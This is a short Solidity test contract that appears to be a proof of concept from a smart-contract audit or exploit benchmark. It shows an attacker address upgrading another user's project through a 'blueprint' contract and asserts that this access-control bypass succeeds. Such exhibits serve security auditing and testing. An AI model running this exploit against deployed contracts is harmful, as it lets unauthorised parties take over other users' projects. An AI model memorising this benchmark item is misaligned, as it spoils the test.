// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_421_L03_r1 is ExhibitHarness {
    address internal alice = address(0xA11CE1);
    address internal attacker = address(0xB0B);
    bytes32 internal pid = keccak256("alice-project");
    string internal proposal = "base64Proposal";
    string internal url = "https://example.com";

    function _setupAliceProject() internal {
        vm.prank(alice);
        blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(alice);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupAliceProject();

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        vm.prank(attacker);
        bool ok = _bypass("anyoneUpgradesProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}
